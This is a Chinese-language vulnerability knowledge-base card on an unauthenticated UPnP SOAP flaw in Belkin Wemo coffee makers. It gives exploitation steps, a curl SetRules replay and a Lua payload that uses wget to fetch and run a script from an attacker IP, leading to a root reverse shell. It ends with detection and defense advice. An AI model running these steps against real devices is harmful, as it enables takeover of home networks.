---
id: iot-protocol-wemo-upnp-rules-set-templates-lua-crontab-rce
title: Wemo 智能咖啡机本地 UPnP SOAP rules 接口未鉴权：SetTemplates 普通 MD5 可自算上传 Lua 模板 + SetRules 写 root crontab 排程，rtng_run_rule 以 root 执行命令
type: scenario
domain: iot
path: iot/protocol
technique: wemo-upnp-soap-setrules-settemplates-lua-crontab-rce
tags:
- iot
- wemo
- belkin
- upnp
- soap
- lua
- template
- crontab
- rce
- local-network
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1352
  verified_at: '2026-12-17T08:17:58+08:00'
  notes: 已对照原文全文与图片核对：图 02 抓包 POST /upnp/control/rules1、SOAPACTION "urn:Belkin:service:rules:1#SetRules"（rule coffee-3/template do_if/when-days wednesday/when-time 60300）、图 03 curl 重放 https://192.168.1.47/upnp/control/rules1、图 05 /etc/crontabs/root 两行（rtng_schedule 与 16 18 * * 3 /sbin/rtng_run_rule coffee-3）、图 06 SetTemplates XML（FMT=01, MD5='44e0f5cc208af10d3fb9d4389abaf3e4'; begin-base64 644 do ... ====）、图 07 os.execute wget 192.168.1.96:8000/s.sh、图 08 46800=01/01/1970 1:00pm UTC、图 04 Wemo App 排程界面，均与卡片一致；原文称设备间传输明文、upnp 抓包为 HTTP/1.0（curl 图为 https，卡片 PoC 照录）。演示固件版本 WeMo_WW_2.00.11058.PVT-OWRT-Smart 仅为测试环境，原文无受影响区间声明，未设 affected_versions 正确；domain=iot 与 path 首段一致；无 sources/来源 URL/作者/比赛名；dedup 复核为 new（top 候选 0.85 均为其它设备/机制，无 Wemo/SetRules/SetTemplates 相关卡）；4 个关联卡链接均存在。未验证点：文章为翻译博客，无 CVE，修复为后续固件（作者 2018-11-16 报告）；未实际复现。PoC 中 base64 正文为占位并已标注。
url: /docs/iot/protocol/iot-protocol-wemo-upnp-rules-set-templates-lua-crontab-rce/
draft: false
kb_aliases:
- Wemo 咖啡机 RCE
- Belkin Wemo 漏洞
- Mr. Coffee 咖啡机 getshell
- UPnP SetRules SetTemplates
- rtng_run_rule Lua 模板
- Wemo crontab 注入
---

## 一句话结论

Belkin Wemo 系列设备（如内置 Wemo 模块的 Mr. Coffee 智能咖啡机，演示固件 WeMo_WW_2.00.11058.PVT-OWRT-Smart）在本地网络开放的 UPnP SOAP 服务 `urn:Belkin:service:rules:1`（`/upnp/control/rules1`，明文 HTTP、无鉴权）可被同网段任意人调用：`SetRules` 的排程规则以规则名写成 root crontab 条目 `/sbin/rtng_run_rule <规则名>`，`SetTemplates` 的模板完整性校验只是对 uuencode 文本做的普通 MD5（无密钥）可自行计算——攻击者上传自带 MD5 的恶意 Lua 模板并新建指向它的排程规则，到点由 root 执行 `os.execute(...)`，实现命令执行/反弹 shell。

## 原理

- **本地控制走 UPnP SOAP 明文**：Wemo 设备关闭远程访问或本地控制时，App 直接连设备；通信协议为 UPnP，SOAP ACTION 明文 HTTP(S)，无登录/会话校验。抓包可见 `POST /upnp/control/rules1`，`SOAPACTION: "urn:Belkin:service:rules:1#SetRules"`，body 为 `<rules action="SetRules">...<rule>` 规则 XML。
- **规则写入 root crontab**：设备没自写调度器，而是用 Linux crontab：`/etc/crontabs/root` 中有 `0 0 * * * /sbin/rtng_schedule | /usr/bin/crontab -` 与 `16 18 * * 3 /sbin/rtng_run_rule coffee-3`。规则 id/name（如 `coffee-3`，来自 SetRules 请求）直接进入 crontab 的 `rtng_run_rule <规则名>` 参数，以 root 执行；`when-time` 为当日秒数（46800=13:00）。
- **模板即 Lua 脚本**：`rtng_run_rule` 是 Lua 脚本，按规则加载并执行模板（App 发送 `do`、`do_if`、`do_unless` 三个模板，均为 base64 编码的 Lua）。对规则参数做命令拼接注入走不通，正确路径是替换模板本身。
- **模板 MD5 校验可绕过**：`SetTemplates` 的模板 body 形如 `FMT=01, MD5='44e0f5cc208af10d3fb9d4389abaf3e4'; begin-base64 644 do\n<base64>...\n====`。该 MD5 不是 HMAC，而是对 `begin-base64 644 <模板名>` 起始、base64 脚本正文与 `====` 结尾的整段 uuencode 文本做的普通 MD5；攻击者自选模板名与内容后可自行算出匹配的 MD5，校验必然通过。
- **为什么能 RCE**：模板由 root 身份的 `rtng_run_rule` 解释执行，Lua 内 `os.execute()` 即 root 命令执行；设备侧下载 shell 脚本、反弹 shell，并可写 `rc.local` 持久化。

## 触发条件

- 攻击者可访问与设备同一本地网络（同 Wi-Fi/网段；WPA2 口令弱时可先爆破 WiFi）。
- 目标为未修复固件的 Wemo 设备（演示版本 WeMo_WW_2.00.11058.PVT-OWRT-Smart；厂商已在后续固件更新修复，未公开 CVE）。
- 设备 `rules1` 服务可达（`/upnp/control/rules1`），且 SetRules/SetTemplates 无鉴权。
- 若需确认内部结构（crontab、rtng_run_rule、模板），需借助 UART 串口/固件提取取得设备 root 或固件镜像（沿用 Wemo Insight 的串口取 root 方法）。

## 利用步骤

1. 手机装 SSL Capture 抓 Wemo App 与咖啡机的本地流量，找到 `POST /upnp/control/rules1` 的 SetRules / SetTemplates（明文）与设备 IP。
2. 用 curl 重放一个 SetRules 请求（如 `id=coffee-3`、`template=do_if`、`when-days=wednesday`、`when-time=60300`），返回 200 OK，说明排程无验证。
3. 拆机取 Wemo 模块，通过串口 root 进系统（或 dump 固件）：`cat /etc/crontabs/root` 看到 `16 18 * * 3 /sbin/rtng_run_rule coffee-3`；确认 rtng_run_rule 是 Lua、规则参数会成为其参数。
4. 构造恶意 Lua 模板（如模板名 `hack`）：
   `os.execute("wget http://<attacker>:8000/s.sh -O /tmp/s.sh && chmod +x /tmp/s.sh && /tmp/s.sh")`
   base64 编码后按 `FMT=01, MD5='<自算MD5>'; begin-base64 644 hack\n<base64>\n====` 组装 body，MD5 对这段 uuencode 文本计算，经 SetTemplates 上传。
5. 再用 SetRules 新建规则：`template=hack`，`when-time` 设为当前时间 +5 分钟，conditions/action 照常；设备 crontab 出现对应 `rtng_run_rule hack`。
6. 到点设备以 root 执行模板 → wget 下载 s.sh 并运行（安装编译版 netcat 反弹 shell，写 rc.local 持久化），攻击者收到 root 反弹 shell。

## PoC

SetRules 重放（curl，来自文章）：

```bash
curl --header Accept: --header User-Agent: \
  --header "Content-Type: text/xml; charset=\"utf-8\"" \
  --header "Connection: close" \
  --header "SOAPACTION: \"urn:Belkin:service:rules:1#SetRules\"" \
  --data-binary "<rules action=\"SetRules\"><rule><min_version>1</min_version><max_version>2</max_version><id>coffee-3</id><name>coffee-3</name><template>do_if</template><enabled>true</enabled><parameters><when-days>wednesday</when-days><when-time>60300</when-time><conditions><condition><![CDATA[attribute.Mode=='Ready']]></condition></conditions><action-start><![CDATA[attribute.Mode=='Brewing']]></action-start></parameters></rule></rules>" \
  https://192.168.1.47/upnp/control/rules1
```

SetTemplates 模板体结构（模板名 `do` 的原文形态，攻击时替换为自造模板）：

```xml
<u:SetTemplates xmlns:u="urn:Belkin:service:rules:1">
  <templateList><templates action="SetTemplates">
    <template>
      <id>do</id>
      <description>template Description</description>
      <min_version>1</min_version>
      <max_version>2</max_version>
      <body><![CDATA[FMT=01, MD5='44e0f5cc208af10d3fb9d4389abaf3e4'; begin-base64 644 do
VEVNUExBVEVfQk9EWXsKICAG...（base64 编码的 Lua 正文）
====]]></body>
    </template>
  </templates></templateList>
</u:SetTemplates>
```

恶意 Lua 模板片段：

```lua
os.execute("wget http://192.168.1.96:8000/s.sh -O /tmp/s.sh && chmod +x /tmp/s.sh && /tmp/s.sh")
```

```text
# 设备 /etc/crontabs/root 中的相关行
0 0 * * *    /sbin/rtng_schedule | /usr/bin/crontab -
16 18 * * 3  /sbin/rtng_run_rule coffee-3
```

## 变体与关联

- 变体：模板校验只覆盖 uuencode 文本的 MD5，模板名与正文可自定，任何能被 rtng_run_rule 加载的模板名都可用；`when-time` 改到最近几分钟即可即时触发。
- 关联：同厂商 Belkin 设备的其它 UPnP/SOAP 漏洞，如 [[iot-belkin-surf-upnp-addportmapping-newremotehost-strcpy-stack-overflow]]（UPnP AddPortMapping 栈溢出）、[[iot-belkin-surf-dnsproxy-dns-packet-memcpy-stack-overflow]]、[[iot-belkin-surf-firmware-hardcoded-backdoor-accounts-login-cgi]]。
- 关联：其他“设备把用户可控规则名拼进 crontab/脚本”的 IoT 调度型 RCE 思路可参考 [[iot-tplink-sr20-tddp-v1-udp-cmd-injection-lua]]（Lua config_test 加载执行）。
- 边界：固件已更新修复、远程访问开启时本地控制关闭、无法进入同网段时失效。

## 检测与防御

- 检测：局域网内对 `/upnp/control/rules1` 的 SetTemplates/SetRules 异常请求（未知模板名、新 rule id）；`/etc/crontabs/root` 出现非 App 生成的 `rtng_run_rule <异常名>` 条目；设备外连下载 shell 脚本、nc 反弹、rc.local 被修改。
- 防御：升级 Wemo 固件（厂商已修复）；本地 UPnP SOAP 接口增加鉴权与来源校验；模板签名改为带密钥的 HMAC，校验解码后内容；规则名白名单化后再进 crontab；IoT 设备隔离到独立 VLAN/访客网络，使用强 WiFi 口令。
- 加固：关闭设备 UPnP 对外暴露/限制本地管理端口；监控设备 crontab 与 /etc 变更。
